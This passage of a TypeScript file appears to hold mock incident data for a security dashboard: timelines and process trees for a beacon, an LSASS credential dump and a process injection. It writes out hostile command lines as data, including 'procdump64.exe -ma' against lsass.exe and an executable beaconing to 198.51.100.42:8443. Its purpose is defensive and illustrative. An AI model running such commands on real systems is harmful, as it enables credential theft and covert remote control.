          associatedEventIds: ['evt-1003', 'evt-1004', 'evt-1005'],
          children: [
            {
              processId: 7420,
              parentProcessId: 6104,
              processName: 'cmd.exe',
              imagePath: 'C:\\Windows\\System32\\cmd.exe',
              commandLine: 'C:\\Windows\\System32\\cmd.exe /c "C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe"',
              startTime: '10:31:16 UTC',
              isSuspicious: true,
              threatLevel: 'High',
              associatedEventIds: [],
              children: [
                {
                  processId: 8816,
                  parentProcessId: 7420,
                  processName: 'update_agent.exe',
                  imagePath: 'C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe',
                  commandLine: '"C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe" --beacon=198.51.100.42:8443',
                  startTime: '10:31:17 UTC',
                  isSuspicious: true,
                  threatLevel: 'Critical',
                  associatedEventIds: ['evt-1006', 'evt-1007'],
                  children: []
                }
              ]
            }
          ]
        }
      ]
    }
  ]
};

export const INITIAL_TIMELINE_INC002: TimelineEvent[] = [
  {
    id: 'tl-201',
    timestamp: '11:14:05 UTC',
    title: 'Privileged Terminal Session Spawned',
    description: 'Elevated cmd.exe shell launched by corp\\admin.sys on Domain Controller WIN-ADMIN-003',
    phase: 'Initial Access',
    severity: 'Informational',
    mitreTechnique: 'T1078.002 – Domain Accounts',
    processName: 'cmd.exe',
    pid: 4100,
    eventRefId: 'evt-2001'
  },
  {
    id: 'tl-202',
    timestamp: '11:14:15 UTC',
    title: 'Sysinternals ProcDump Invoked',
    description: 'procdump64.exe executed with flags targeting lsass.exe process ID 652',
    phase: 'Credential Access',
    severity: 'Critical',
    mitreTechnique: 'T1003.001 – LSASS Memory',
    processName: 'procdump64.exe',
    pid: 9112,
    eventRefId: 'evt-2002'
  },
  {
    id: 'tl-203',
    timestamp: '11:14:22 UTC',
    title: 'Full LSASS Minidump Written to Public Path',
    description: 'LSASS process memory written to C:\\Users\\Public\\lsass.dmp (84.2 MB) (Sigma Rule SIG-WIN-005 triggered)',
    phase: 'Collection',
    severity: 'Critical',
    mitreTechnique: 'T1003.001 – LSASS Memory',
    processName: 'procdump64.exe',
    pid: 9112,
    eventRefId: 'evt-1008'
  },
  {
    id: 'tl-204',
    timestamp: '11:15:30 UTC',
    title: 'SOC Isolation Protocol Initiated',
    description: 'Analyst Aarya triggered network isolation and forced credential rotation for domain admin',
    phase: 'Containment',
    severity: 'High',
    mitreTechnique: 'M1040 – Behavior Prevention',
    processName: 'argus-sensor.exe',
    pid: 1104,
    eventRefId: 'evt-2003'
  }
];

export const INITIAL_PROCESS_TREE_INC002: ProcessNode = {
  processId: 1040,
  parentProcessId: 688,
  processName: 'services.exe',
  imagePath: 'C:\\Windows\\System32\\services.exe',
  commandLine: 'C:\\Windows\\System32\\services.exe',
  startTime: '06:00:00 UTC',
  isSuspicious: false,
  threatLevel: 'Benign',
  associatedEventIds: [],
  children: [
    {
      processId: 652,
      parentProcessId: 1040,
      processName: 'lsass.exe',
      imagePath: 'C:\\Windows\\System32\\lsass.exe',
      commandLine: 'C:\\Windows\\System32\\lsass.exe',
      startTime: '06:00:02 UTC',
      isSuspicious: false,
      threatLevel: 'Benign',
      associatedEventIds: ['evt-1008'],
      children: []
    },
    {
      processId: 4100,
      parentProcessId: 1040,
      processName: 'cmd.exe',
      imagePath: 'C:\\Windows\\System32\\cmd.exe',
      commandLine: 'C:\\Windows\\System32\\cmd.exe /k',
      startTime: '11:14:05 UTC',
      isSuspicious: false,
      threatLevel: 'Low',
      associatedEventIds: [],
      children: [
        {
          processId: 9112,
          parentProcessId: 4100,
          processName: 'procdump64.exe',
          imagePath: 'C:\\Users\\admin.sys\\Downloads\\procdump64.exe',
          commandLine: 'procdump64.exe -ma 652 C:\\Users\\Public\\lsass.dmp',
          startTime: '11:14:22 UTC',
          isSuspicious: true,
          threatLevel: 'Critical',
          associatedEventIds: ['evt-1008'],
          children: []
        }
      ]
    }
  ]
};

export const INITIAL_TIMELINE_INC003: TimelineEvent[] = [
  {
    id: 'tl-301',
    timestamp: '16:40:02 UTC',
    title: 'Unsigned Binary Executed in Dev Environment',
    description: 'dev_build.exe executed by corp\\dev.ops on workstation WIN-DEV-004',
    phase: 'Execution',
    severity: 'Medium',
    mitreTechnique: 'T1204.002 – Malicious File',
    processName: 'dev_build.exe',
    pid: 5312,
    eventRefId: 'evt-3001'
  },
  {
    id: 'tl-302',
    timestamp: '16:40:12 UTC',
    title: 'Suspicious Memory Allocation (PAGE_EXECUTE_READWRITE)',
    description: 'VirtualAllocEx called on target svchost.exe PID 1040 with RWX permissions',
    phase: 'Defense Evasion',
    severity: 'High',
    mitreTechnique: 'T1055 – Process Injection',
    processName: 'dev_build.exe',
    pid: 5312,
    eventRefId: 'evt-3002'
  },
  {
    id: 'tl-303',
    timestamp: '16:40:20 UTC',
    title: 'Remote Thread Injected into svchost.exe',
    description: 'CreateRemoteThread invoked targeting legitimate service host (Sigma Rule SIG-WIN-003 triggered)',
    phase: 'Privilege Escalation',
    severity: 'Critical',
    mitreTechnique: 'T1055.012 – Process Hollowing',
    processName: 'svchost.exe',
    pid: 1040,
    eventRefId: 'evt-3003'
  },
  {
    id: 'tl-304',
    timestamp: '16:42:00 UTC',
    title: 'Host Isolated and Process Terminated',
    description: 'Injected svchost instance terminated and host WIN-DEV-004 placed under forensic quarantine',
    phase: 'Containment',
    severity: 'High',
    mitreTechnique: 'M1040 – Behavior Prevention',
    processName: 'argus-sensor.exe',
    pid: 1104,
    eventRefId: 'evt-3004'
  }
];

export const INITIAL_PROCESS_TREE_INC003: ProcessNode = {
  processId: 688,
  parentProcessId: 4,
  processName: 'services.exe',
  imagePath: 'C:\\Windows\\System32\\services.exe',
  commandLine: 'C:\\Windows\\System32\\services.exe',
  startTime: '04:00:00 UTC',
  isSuspicious: false,
  threatLevel: 'Benign',
  associatedEventIds: [],
  children: [
    {
      processId: 1040,
      parentProcessId: 688,
      processName: 'svchost.exe',
      imagePath: 'C:\\Windows\\System32\\svchost.exe',
      commandLine: 'C:\\Windows\\system32\\svchost.exe -k netsvcs -p',
      startTime: '04:00:10 UTC',
      isSuspicious: true,
      threatLevel: 'Critical',
      associatedEventIds: ['evt-3003'],
      children: []
    },
    {
      processId: 5312,
      parentProcessId: 2190,
      processName: 'dev_build.exe',
      imagePath: 'C:\\Users\\dev.ops\\AppData\\Local\\Temp\\dev_build.exe',
      commandLine: '"C:\\Users\\dev.ops\\AppData\\Local\\Temp\\dev_build.exe" --inject',
      startTime: '16:40:02 UTC',
      isSuspicious: true,
      threatLevel: 'High',
      associatedEventIds: ['evt-3001', 'evt-3002'],
      children: []
    }
  ]
};



